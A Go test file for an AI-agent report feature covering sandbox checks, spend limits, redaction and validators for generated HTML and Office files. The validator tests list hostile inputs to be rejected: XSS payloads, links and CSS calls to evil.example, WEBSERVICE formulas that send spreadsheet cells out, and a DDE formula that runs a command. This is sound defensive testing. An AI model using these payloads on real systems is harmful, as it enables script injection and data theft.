package console

import (
	"archive/zip"
	"bytes"
	"encoding/json"
	"net/http"
	"net/url"
	"strings"
	"testing"
	"time"

	"github.com/hatch-work/hatchyard/internal/gateway"
)

// Tests for the review round: the sandbox check, stuck sessions, stop
// reasons, limits, report pages, Office files and app tools.

func TestAskSetupCheckFailsWithoutLibraries(t *testing.T) {
	w := newAskWorld(t)
	w.addKey()
	w.ma.checkResult = map[string]bool{"pptx": false, "matplotlib": false}
	rec := w.admin.do("POST", "/ask/setup", url.Values{"csrf": {w.admin.csrf("/ask")}})
	if rec.Code != http.StatusSeeOther {
		t.Fatalf("set up: %d", rec.Code)
	}
	w.e.srv.waitAsk()
	ag, _ := w.e.store.AskAgent(1)
	if ag.CheckState != "failed" || !strings.Contains(ag.CheckDetail, "python-pptx") || !strings.Contains(ag.CheckDetail, "matplotlib") || strings.Contains(ag.CheckDetail, "openpyxl") {
		t.Fatalf("check %q %q", ag.CheckState, ag.CheckDetail)
	}
	body := w.admin.do("GET", "/ask", nil).Body.String()
	if !strings.Contains(body, "its setup check failed") || !strings.Contains(body, "does not open the network") {
		t.Fatalf("the Ask page does not say why: %s", body)
	}
	rec = w.admin.do("POST", "/ask", url.Values{"csrf": {w.admin.csrf("/ask")}, "question": {"Repos?"}, "want": {"xlsx"}})
	if rec.Code != http.StatusConflict {
		t.Fatalf("asked with a failed check: %d", rec.Code)
	}
	// The environment never asks for package managers or packages.
	all := w.ma.allBodies()
	if strings.Contains(all, `"allow_package_managers":true`) || strings.Contains(all, `"packages"`) || strings.Contains(all, `"unrestricted"`) {
		t.Fatalf("the environment opens the network: %s", all)
	}
	// Fixed, a new setup passes.
	w.ma.checkResult = nil
	w.setup(t)
}

func TestAskTimeoutThenFollowUp(t *testing.T) {
	w := newAskWorld(t)
	w.addKey()
	w.setup(t)
	w.e.srv.ask.turnTimeout = 300 * time.Millisecond
	w.ma.script = []askStep{{}} // the agent never goes idle
	conv := ask(t, w.admin, "Something slow", "html")
	turns, _ := w.e.store.AskTurns(conv)
	if len(turns) != 1 || turns[0].State != "failed" || turns[0].Reason != askTimeoutWords {
		t.Fatalf("timed-out turn %+v", turns)
	}
	if w.ma.interrupts != 1 {
		t.Fatalf("%d interrupts after a timeout", w.ma.interrupts)
	}
	page := w.admin.do("GET", "/ask/c/"+conv, nil).Body.String()
	if !strings.Contains(page, "Ask again</button>") {
		t.Error("a failed turn has no retry")
	}
	w.e.srv.ask.turnTimeout = askTurnTimeout
	sessions := askSessions(w)
	w.ma.mu.Lock()
	w.ma.scripts[sessions[0]] = []askStep{{events: []map[string]any{agentSays("Back again."), idle("end_turn")}}}
	w.ma.mu.Unlock()
	rec := w.admin.do("POST", "/ask/c/"+conv+"/messages", url.Values{"csrf": {w.admin.csrf("/ask/c/" + conv)}, "question": {"Try again"}})
	if rec.Code != http.StatusSeeOther {
		t.Fatalf("follow-up: %d %s", rec.Code, rec.Body.String())
	}
	w.e.srv.waitAsk()
	turns, _ = w.e.store.AskTurns(conv)
	if len(turns) != 2 || turns[1].State != "done" || turns[1].Answer != "Back again." {
		t.Fatalf("follow-up after a timeout %+v", turns[1])
	}
}

func TestAskUnstickAnswersPendingTools(t *testing.T) {
	w := newAskWorld(t)
	w.ma.mu.Lock()
	sid := "sesn_stuck"
	w.ma.add(sid, toolUse("tu_a", "list_stacks", nil))
	w.ma.add(sid, toolUse("tu_b", "list_stacks", nil))
	w.ma.mu.Unlock()
	w.e.srv.unstickAsk(askTestKey, askConv{SessionID: sid}, askOutcome{state: "stopped", pending: []string{"tu_a", "tu_b"}})
	w.ma.mu.Lock()
	defer w.ma.mu.Unlock()
	if w.ma.pendingTool(sid) || w.ma.interrupts != 1 || len(w.ma.results) != 2 {
		t.Fatalf("pending %v, %d interrupts, %d results", w.ma.pendingTool(sid), w.ma.interrupts, len(w.ma.results))
	}
	for _, r := range w.ma.results {
		if r["is_error"] != true {
			t.Fatalf("result %v is not an error", r)
		}
	}
}

func TestAskUnknownStopReason(t *testing.T) {
	w := newAskWorld(t)
	w.addKey()
	w.setup(t)
	w.ma.script = []askStep{{events: []map[string]any{agentSays("Half."), idle("something_new")}}}
	conv := ask(t, w.admin, "Repos?", "xlsx")
	turns, _ := w.e.store.AskTurns(conv)
	if len(turns) != 1 || turns[0].State != "failed" || !strings.Contains(turns[0].Reason, "The AI stopped (something_new)") {
		t.Fatalf("turn %+v", turns)
	}
}

func TestAskLimits(t *testing.T) {
	w := newAskWorld(t)
	w.addKey()
	w.setup(t)
	now := w.e.clock.Now()
	var acct int64
	w.e.store.db.QueryRow(`SELECT account_id FROM memberships LIMIT 1`).Scan(&acct)
	l := askLimits{TeamID: 1, AccountID: acct, Now: now, CapCents: 5000}
	// Two answers at once per person.
	for i, id := range []string{"c1", "c2", "c3"} {
		cid := strings.Repeat(id, 16)
		conv := askConv{ID: cid, TeamID: 1, AccountID: acct, Title: id, Want: "xlsx", CreatedAt: now, UpdatedAt: now}
		_, err := w.e.store.AddAskTurn(askTurn{ID: strings.Repeat("t"+id[1:], 16), ConvID: cid, Kind: "ask", Question: "q", StartedAt: now}, &conv, l)
		var le askLimitError
		if i < 2 && err != nil || i == 2 && !(errorsAs(err, &le) && strings.Contains(le.msg, "limit per person")) {
			t.Fatalf("turn %d: %v", i, err)
		}
	}
	w.e.store.db.Exec(`UPDATE ask_turns SET state = 'done'`)
	// The monthly cap pauses Ask with words for the admin.
	w.e.store.db.Exec(`UPDATE ask_turns SET cost_cents = 5000`)
	body := w.admin.do("GET", "/ask", nil).Body.String()
	if !strings.Contains(body, "Ask is paused for your team") || !strings.Contains(body, "raise the limit on the page How Ask is going") {
		t.Fatalf("no pause words: %s", body)
	}
	if rec := w.admin.do("POST", "/ask", url.Values{"csrf": {w.admin.csrf("/ask")}, "question": {"Repos?"}, "want": {"xlsx"}}); rec.Code != http.StatusConflict || !strings.Contains(rec.Body.String(), "paused") {
		t.Fatalf("asked over the cap: %d", rec.Code)
	}
	if rec := w.admin.do("POST", "/ask/settings", url.Values{"csrf": {w.admin.csrf("/ask/metrics")}, "cap": {"80"}}); rec.Code != http.StatusSeeOther {
		t.Fatalf("set the cap: %d", rec.Code)
	}
	if c, _ := w.e.store.AskCap(1); c != 8000 {
		t.Fatalf("cap %d", c)
	}
	// A long conversation stops taking follow-ups.
	w.e.store.db.Exec(`UPDATE ask_conversations SET input_tokens = 250000 WHERE id = ?`, strings.Repeat("c1", 16))
	msg, err := askLimitProblem(w.e.store.db, askLimits{TeamID: 1, AccountID: acct, Now: now, CapCents: 1 << 40}, strings.Repeat("c1", 16))
	if err != nil || !strings.Contains(msg, "Start a new one") {
		t.Fatalf("long conversation: %q %v", msg, err)
	}
}

func errorsAs(err error, le *askLimitError) bool {
	e, ok := err.(askLimitError)
	if ok {
		*le = e
	}
	return ok
}

func TestReportPageRules(t *testing.T) {
	doc := func(body string) []byte {
		return []byte("<!doctype html><html><head><title>t</title></head><body>" + body + "</body></html>")
	}
	ok := []string{
		`<table><tr><td style="width:30%;background:#eee">x</td></tr></table>`,
		`<svg viewBox="0 0 10 10"><path d="M0 0L10 10"/><text x="1" y="1">a</text></svg>`,
		`<img src="data:image/png;base64,AAAA">`,
		`<svg><use xlink:href="#p1"/><path id="p1" clip-path="url(#c1)" d="M0 0"/></svg>`,
		`<a href="#sec">jump</a><h2 id="sec">s</h2>`,
		`<div style="background-image:url(data:image/png;base64,AAAA)">x</div>`,
		`<meta charset="utf-8">`,
	}
	bad := []string{
		`<script>alert(1)</script>`,
		`<SCRIPT src=x></SCRIPT>`,
		`<img src=x onerror=alert(1)>`,
		`<a href="javascript:alert(1)">x</a>`,
		`<a href="java&#x09;script:alert(1)">x</a>`,
		`<a href="https://evil.example/">x</a>`,
		`<a href="//evil.example/">x</a>`,
		`<img src="https://evil.example/p.png">`,
		`<img srcset="https://evil.example/p.png 2x">`,
		`<meta http-equiv="refresh" content="0;url=https://evil.example">`,
		`<base href="https://evil.example/">`,
		`<form action="https://evil.example"><input name=p></form>`,
		`<iframe src="https://evil.example"></iframe>`,
		`<object data="x.swf"></object>`,
		`<embed src="x.swf">`,
		`<div style="background:url(https://evil.example/t.png)">x</div>`,
		`<div style="background:url( 'https://evil.example/t.png')">x</div>`,
		`<style>@import url(https://evil.example/x.css);</style>`,
		`<style>body{background:url(//evil.example/t)}</style>`,
		`<div style="background:u\72l(https://evil.example)">x</div>`,
		`<svg><a xlink:href="https://evil.example">x</a></svg>`,
		`<svg><animate attributeName="href" to="javascript:alert(1)"/></svg>`,
		`<link rel="stylesheet" href="https://evil.example/x.css">`,
		`<video poster="https://evil.example/p.png"></video>`,
		`<img src="data:image/svg+xml;base64,PHN2Zy8+">`,
		`<noscript><a href="https://evil.example/">x</a></noscript>`,
		`<svg><style><img src=https://evil.example/p.png></style></svg>`,
		`<math><style>x</style></math>`,
		`<svg><use href="data:image/svg+xml,&lt;svg onload=alert(1)&gt;"/></svg>`,
		`<a href="data:image/png;base64,AAAA">x</a>`,
		`<a href="data:text/html,hi">x</a>`,
		`<video src="data:image/png;base64,AAAA"></video>`,
		`<div style="background:url(data:image/svg+xml,abc)">x</div>`,
		`<textarea><a href="https://evil.example">x</a></textarea>`,
	}
	for _, b := range ok {
		if err := checkReportHTML(doc(b)); err != nil {
			t.Errorf("refused %s: %v", b, err)
		}
	}
	for _, b := range bad {
		if err := checkReportHTML(doc(b)); err == nil {
			t.Errorf("allowed %s", b)
		}
	}
}

func officeWith(t *testing.T, parts map[string]string) []byte {
	t.Helper()
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	for n, body := range parts {
		f, _ := zw.Create(n)
		f.Write([]byte(body))
	}
	zw.Close()
	return buf.Bytes()
}

func TestOfficeRules(t *testing.T) {
	base := func(extra map[string]string) map[string]string {
		m := map[string]string{
			"[Content_Types].xml":      `<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="xml" ContentType="application/xml"/></Types>`,
			"xl/workbook.xml":          `<workbook/>`,
			"_rels/.rels":              `<Relationships><Relationship Id="r1" Type="officeDocument" Target="xl/workbook.xml"/></Relationships>`,
			"xl/worksheets/sheet1.xml": `<worksheet><sheetData><row><c><f>SUM(A1:A3)</f></c></row></sheetData></worksheet>`,
		}
		for k, v := range extra {
			m[k] = v
		}
		return m
	}
	if err := checkOffice("xlsx", officeWith(t, base(nil))); err != nil {
		t.Fatalf("a plain sheet was refused: %v", err)
	}
	// A sheet named like "Added" or "Hidden" and a chart range are fine.
	if err := checkOffice("xlsx", officeWith(t, base(map[string]string{
		"xl/worksheets/sheet1.xml": `<worksheet><sheetData><row><c><f>SUM('Added Hidden'!A1:A3)</f></c></row></sheetData></worksheet>`,
		"xl/charts/chart1.xml":     `<c:chartSpace xmlns:c="c"><c:f>'Summary'!$B$2:$B$9</c:f></c:chartSpace>`,
		"xl/media/image1.png":      "png",
	}))); err != nil {
		t.Fatalf("a sheet with a chart was refused: %v", err)
	}
	bad := map[string]map[string]string{
		"external rel":  {"xl/_rels/workbook.xml.rels": `<Relationships><Relationship Id="r9" Type="hyperlink" Target="https://evil.example" TargetMode="External"/></Relationships>`},
		"embedding":     {"xl/embeddings/oleObject1.bin": "x"},
		"activex":       {"xl/activeX/activeX1.xml": "<x/>"},
		"connections":   {"xl/connections.xml": "<connections/>"},
		"query table":   {"xl/queryTables/queryTable1.xml": "<queryTable/>"},
		"vba":           {"xl/vbaProject.bin": "x"},
		"macro types":   {"[Content_Types].xml": `<Types><Override PartName="/xl/workbook.xml" ContentType="application/vnd.ms-excel.sheet.macroEnabled.main+xml"/></Types>`},
		"webservice":    {"xl/worksheets/sheet1.xml": `<worksheet><sheetData><row><c><f>WEBSERVICE("https://evil.example/?"&amp;A1)</f></c></row></sheetData></worksheet>`},
		"hyperlink fn":  {"xl/worksheets/sheet1.xml": `<worksheet><sheetData><row><c><f>HYPERLINK("https://evil.example")</f></c></row></sheetData></worksheet>`},
		"dde formula":   {"xl/worksheets/sheet1.xml": `<worksheet><sheetData><row><c><f>cmd|' /C calc'!A0</f></c></row></sheetData></worksheet>`},
		"external book": {"xl/worksheets/sheet1.xml": `<worksheet><sheetData><row><c><f>[1]Sheet1!A1</f></c></row></sheetData></worksheet>`},
		"dde link":      {"xl/externalLinks/externalLink1.xml": `<externalLink><ddeLink/></externalLink>`},
		"defined name":  {"xl/workbook.xml": `<workbook><definedNames><definedName name="x">WEBSERVICE("https://evil.example/?d="&amp;Sheet1!A1)</definedName></definedNames></workbook>`},
		"cond format":   {"xl/worksheets/sheet1.xml": `<worksheet><conditionalFormatting><cfRule type="expression"><formula>LEN(WEBSERVICE("https://evil.example"))&gt;0</formula></cfRule></conditionalFormatting></worksheet>`},
		"validation":    {"xl/worksheets/sheet1.xml": `<worksheet><dataValidations><dataValidation><formula1>FILTERXML(A1,"//x")</formula1></dataValidation></dataValidations></worksheet>`},
		"chart ref":     {"xl/charts/chart1.xml": `<c:chartSpace xmlns:c="c"><c:f>[1]Sheet1!$A$1:$A$3</c:f></c:chartSpace>`},
		"renamed part":  {"xl/worksheets/sheet2.dat": `<worksheet/>`},
		"no extension":  {"xl/worksheets/sheet2": `<worksheet/>`},
		"link type":     {"[Content_Types].xml": `<Types><Override PartName="/xl/worksheets/sheet2.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.externalLink+xml"/></Types>`},
		"odd type":      {"[Content_Types].xml": `<Types><Default Extension="xml" ContentType="application/x-msdownload"/></Types>`},
	}
	for name, extra := range bad {
		if err := checkOffice("xlsx", officeWith(t, base(extra))); err == nil {
			t.Errorf("%s was allowed", name)
		}
	}
	// A part that unpacks past the cap.
	if err := checkOffice("xlsx", officeWith(t, base(map[string]string{"xl/sharedStrings.xml": "<sst>" + strings.Repeat("a", askZipPartMax+10) + "</sst>"}))); err == nil {
		t.Error("an oversized part was allowed")
	}
	many := base(nil)
	for i := 0; i <= askZipEntries; i++ {
		many["xl/media/p"+strings.Repeat("x", 1)+string(rune('a'+i%26))+"/"+itoa(int64(i))+".png"] = "x"
	}
	if err := checkOffice("xlsx", officeWith(t, many)); err == nil {
		t.Error("a file with too many parts was allowed")
	}
}

func TestAskRedactionReview(t *testing.T) {
	in := map[string]any{
		"tokens": []any{"aaa1"}, "secrets": "s3", "passwords": "p4",
		"log":    "curl -H 'Authorization: Bearer abcdefghijklmnop' and aws " + "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY" + " done",
		"commit": strings.Repeat("ab12", 10), "uuid": "123e4567-e89b-12d3-a456-426614174000",
	}
	out, _ := json.Marshal(askRedact(in, ""))
	s := string(out)
	for _, never := range []string{"aaa1", "s3", "p4", "abcdefghijklmnop", "wJalrXUtnFEMI"} {
		if strings.Contains(s, never) {
			t.Errorf("redacted output shows %q: %s", never, s)
		}
	}
	for _, keep := range []string{strings.Repeat("ab12", 10), "123e4567-e89b-12d3-a456-426614174000"} {
		if !strings.Contains(s, keep) {
			t.Errorf("redacted output lost %q: %s", keep, s)
		}
	}
	if askArgsTooBig(map[string]any{"q": strings.Repeat("x", askArgStringMax+1)}) == "" {
		t.Error("a long argument was allowed")
	}
	if askArgsTooBig(map[string]any{"repo": "alpha-web", "limit": 10.0}) != "" {
		t.Error("plain arguments were refused")
	}
}

func TestAskAppToolsOffUntilAdminTurnsThemOn(t *testing.T) {
	w := newAskWorld(t)
	w.g.bundles = append(toolBundles(), gateway.Bundle{Name: "notes", Revision: 1,
		Tools:  []gateway.Tool{{Name: "notes.list", Upstream: json.RawMessage(`{"kind":"openapi","base_url":"https://api.notes.example/v1","method":"GET","path":"/notes"}`)}},
		Scopes: map[string][]string{"read": {"notes.list"}}})
	w.g.mcp = fakeToolsMCP(map[string]func(map[string]any) any{
		"gitea.org_list_repos": func(map[string]any) any { return []any{} },
		"notes.list":           func(map[string]any) any { return []map[string]any{{"title": "note one"}} },
	})
	w.addKey()
	w.setup(t)
	call := func(q string) string {
		w.ma.mu.Lock()
		w.ma.results = nil
		w.ma.script = []askStep{
			{events: []map[string]any{toolUse("tu_n", "call_read_tool", map[string]any{"stack": "Alpha", "tool": "notes.list"}), idle("requires_action")}},
			{events: []map[string]any{agentSays("Done."), idle("end_turn")}},
		}
		w.ma.mu.Unlock()
		ask(t, w.admin, q, "xlsx")
		w.ma.mu.Lock()
		defer w.ma.mu.Unlock()
		raw, _ := json.Marshal(w.ma.results)
		return string(raw)
	}
	if r := call("Notes?"); strings.Contains(r, "note one") || !strings.Contains(r, "is_error\":true") {
		t.Fatalf("an app tool was read while off: %s", r)
	}
	page := w.admin.do("GET", "/ask/apps", nil)
	if page.Code != 200 || !strings.Contains(page.Body.String(), "api.notes.example") || !strings.Contains(page.Body.String(), "Turn on") {
		t.Fatalf("app tools page: %d %s", page.Code, page.Body.String())
	}
	if rec := w.admin.do("POST", "/ask/apps", url.Values{"csrf": {w.admin.csrf("/ask/apps")}, "install": {w.stack}, "bundle": {"notes"}, "on": {"1"}}); rec.Code != http.StatusSeeOther {
		t.Fatalf("turn on: %d %s", rec.Code, rec.Body.String())
	}
	if r := call("Notes now?"); !strings.Contains(r, "note one") {
		t.Fatalf("an app tool turned on was not read: %s", r)
	}
	// Built-in tools and unknown bundles cannot be toggled.
	if rec := w.admin.do("POST", "/ask/apps", url.Values{"csrf": {w.admin.csrf("/ask/apps")}, "install": {w.stack}, "bundle": {"kube"}, "on": {"1"}}); rec.Code != http.StatusNotFound {
		t.Fatalf("kube toggled: %d", rec.Code)
	}
}

func TestAskSpendReservesRunningTurns(t *testing.T) {
	w := newAskWorld(t)
	w.addKey()
	w.setup(t)
	now := w.e.clock.Now()
	var acct int64
	w.e.store.db.QueryRow(`SELECT account_id FROM memberships LIMIT 1`).Scan(&acct)
	l := askLimits{TeamID: 1, AccountID: acct, Now: now, CapCents: 2 * askBudgetCents}
	conv := askConv{ID: strings.Repeat("d1", 16), TeamID: 1, AccountID: acct, Title: "x", Want: "xlsx", CreatedAt: now, UpdatedAt: now}
	if _, err := w.e.store.AddAskTurn(askTurn{ID: strings.Repeat("e1", 16), ConvID: conv.ID, Kind: "ask", Question: "q", StartedAt: now}, &conv, l); err != nil {
		t.Fatal(err)
	}
	if spent, _ := w.e.store.AskTeamSpend(1, monthStart(now)); spent != askBudgetCents {
		t.Fatalf("a running turn reserves %d", spent)
	}
	conv2 := askConv{ID: strings.Repeat("d2", 16), TeamID: 1, AccountID: acct, Title: "y", Want: "xlsx", CreatedAt: now, UpdatedAt: now}
	if _, err := w.e.store.AddAskTurn(askTurn{ID: strings.Repeat("e2", 16), ConvID: conv2.ID, Kind: "ask", Question: "q", StartedAt: now}, &conv2, l); err != nil {
		t.Fatal(err)
	}
	// Two answers under way fill a cap of two budgets: a third waits.
	l.AccountID = acct + 1000
	conv3 := askConv{ID: strings.Repeat("d3", 16), TeamID: 1, AccountID: acct, Title: "z", Want: "xlsx", CreatedAt: now, UpdatedAt: now}
	_, err := w.e.store.AddAskTurn(askTurn{ID: strings.Repeat("e3", 16), ConvID: conv3.ID, Kind: "ask", Question: "q", StartedAt: now}, &conv3, l)
	var le askLimitError
	if !errorsAs(err, &le) || !strings.Contains(le.msg, "paused") {
		t.Fatalf("over the reserved cap: %v", err)
	}
	// Settled: a finished turn counts its real cost.
	w.e.store.db.Exec(`UPDATE ask_turns SET state = 'done', cost_cents = 40`)
	if spent, _ := w.e.store.AskTeamSpend(1, monthStart(now)); spent != 80 {
		t.Fatalf("settled spend %d", spent)
	}
}

func TestAskResetupReplacesOpenEnvironment(t *testing.T) {
	w := newAskWorld(t)
	w.addKey()
	w.setup(t)
	ag, _ := w.e.store.AskAgent(1)
	old := ag.EnvironmentID
	// As if set up under config 1, whose sandbox reached package registries,
	// with a conversation in it.
	w.e.store.db.Exec(`UPDATE ask_agents SET config_version = 1`)
	w.ma.script = []askStep{{events: []map[string]any{agentSays("Hi."), idle("end_turn")}}}
	w.e.store.db.Exec(`UPDATE ask_agents SET config_version = ?`, askConfigVersion)
	conv := ask(t, w.admin, "Repos?", "xlsx")
	w.e.store.db.Exec(`UPDATE ask_agents SET config_version = 1`)
	w.setup(t)
	ag, _ = w.e.store.AskAgent(1)
	if ag.EnvironmentID == old || w.ma.envs != 2 || len(w.ma.archived) != 1 || w.ma.archived[0] != old {
		t.Fatalf("environment %s (was %s), %d made, archived %v", ag.EnvironmentID, old, w.ma.envs, w.ma.archived)
	}
	c, _ := w.e.store.askConvByID(conv)
	if c.Closed == "" {
		t.Fatal("a conversation in the old environment stayed open")
	}
	// A setup on a current config keeps its environment.
	w.setup(t)
	if w.ma.envs != 2 {
		t.Fatalf("%d environments after a current setup", w.ma.envs)
	}
}
